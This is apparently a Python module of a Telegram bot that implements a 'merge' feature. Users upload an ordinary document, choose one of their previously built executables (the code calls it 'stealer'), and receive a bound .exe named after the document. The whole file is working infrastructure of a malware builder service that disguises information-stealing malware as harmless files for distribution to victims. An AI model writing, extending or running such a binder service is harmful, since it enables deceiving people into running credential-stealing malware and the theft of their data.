from __future__ import annotations

import html
import re
from pathlib import Path

from aiogram import F, Router
from aiogram.exceptions import TelegramBadRequest
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import CallbackQuery, FSInputFile, Message

from bot import keyboards, texts, ui
from bot.config import Settings
from bot.db import Database
from bot.services.binder import BinderError, bind
from bot.services.builder import human_size

router = Router(name="merge")

# Bot API caps getFile at 20 MB; anything larger cannot be downloaded by a bot.
# A local Bot API server raises that ceiling to 2 GB.
MAX_HOST_BYTES = 20 * 1024 * 1024


def _host_limit(settings: Settings) -> int:
    if settings.bot_api_base:
        return 1900 * 1024 * 1024
    return MAX_HOST_BYTES
UNSAFE = re.compile(r"[^0-9A-Za-zА-Яа-яЁё _.-]+")


def _safe_stem(name: str) -> str:
    stem = UNSAFE.sub("", Path(name).stem).strip(" .")
    return stem[:32] or "file"


class MergeStates(StatesGroup):
    file = State()
    pick = State()


@router.callback_query(F.data == "merge:start")
async def ask_file(call: CallbackQuery, state: FSMContext) -> None:
    await state.set_state(MergeStates.file)
    await ui.show(call.message, texts.MERGE_INTRO, keyboards.cancel_only())
    await call.answer()


@router.callback_query(F.data == "merge:cancel")
async def cancel_merge(call: CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    await ui.show(call.message, texts.CANCELLED, keyboards.back_menu())
    await call.answer()


@router.message(MergeStates.file, F.document)
async def receive_file(
    message: Message, state: FSMContext, db: Database, settings: Settings
) -> None:
    document = message.document
    if document is None:  # the filter guarantees it; the type checker does not
        await message.answer(texts.MERGE_BAD_FILE)
        return

    limit = _host_limit(settings)
    if document.file_size and document.file_size > limit:
        await message.answer(
            texts.MERGE_TOO_BIG.format(
                size=human_size(document.file_size), limit=human_size(limit)
            )
        )
        return

    builds = await db.list_builds(message.from_user.id, 20)
    if not builds:
        await state.clear()
        await message.answer(texts.MERGE_NO_BUILDS, reply_markup=keyboards.back_menu())
        return

    if not settings.stub_exe.exists():
        await state.clear()
        await message.answer(texts.MERGE_NO_STUB, reply_markup=keyboards.back_menu())
        return

    target = settings.work_dir / f"host_{message.from_user.id}_{document.file_unique_id}"
    try:
        await message.bot.download(document, destination=target)
    except TelegramBadRequest as exc:
        target.unlink(missing_ok=True)
        await message.answer(
            texts.MERGE_NO_DOWNLOAD.format(
                error=html.escape(exc.message or ""), limit=human_size(limit)
            )
        )
        return

    host_name = document.file_name or "document.bin"
    await state.update_data(host_path=str(target), host_name=host_name)
    await state.set_state(MergeStates.pick)

    await message.answer(
        texts.MERGE_PICK.format(
            name=html.escape(host_name), size=human_size(target.stat().st_size)
        ),
        reply_markup=keyboards.build_picker(builds),
    )


@router.message(MergeStates.file)
async def reject_non_file(message: Message) -> None:
    await message.answer(texts.MERGE_BAD_FILE)


@router.message(MergeStates.pick)
async def reject_pick(message: Message) -> None:
    await message.answer(texts.MERGE_BAD_SELECT)


@router.callback_query(MergeStates.pick, F.data.startswith("merge:pick:"))
async def do_merge(
    call: CallbackQuery, state: FSMContext, db: Database, settings: Settings
) -> None:
    build_id = call.data.split(":", 2)[2]
    build = await db.get_build(build_id)
    if build is None or int(build["owner"]) != call.from_user.id:
        await call.answer(texts.MERGE_NOT_FOUND, show_alert=True)
        return

    data = await state.get_data()
    host_path = data.get("host_path")
    host_name = data.get("host_name", "document.bin")

    if not host_path or not Path(host_path).exists():
        await state.clear()
        await call.answer(texts.MERGE_HOST_LOST, show_alert=True)
        return

    stealer = Path(build["exe_path"])
    if not stealer.exists():
        await state.clear()
        await call.answer(texts.BUILD_FILE_GONE, show_alert=True)
        return

    await ui.show(call.message, texts.MERGE_WORK)

    output = settings.builds_dir / f"bound_{build_id}_{_safe_stem(host_name)}.exe"
    try:
        bind(
            settings,
            host_file=Path(host_path).read_bytes(),
            host_name=host_name,
            stealer=stealer,
            output=output,
        )
    except (BinderError, OSError) as exc:
        await state.clear()
        await ui.show(
            call.message,
            texts.MERGE_FAILED.format(error=html.escape(str(exc)[:200])),
            keyboards.back_menu(),
        )
        await call.answer()
        return
    finally:
        Path(host_path).unlink(missing_ok=True)

    size = output.stat().st_size
    await db.add_log(
        "merge", build_id, "", "", f"{host_name} -> {output.name}", owner=call.from_user.id
    )

    await state.clear()

    await call.message.answer_document(
        FSInputFile(output, filename=output.name),
        caption=texts.MERGE_DONE.format(
            name=html.escape(host_name),
            build=html.escape(build["name"]),
            size=human_size(size),
        ),
        reply_markup=keyboards.back_menu(),
    )
    await call.answer()
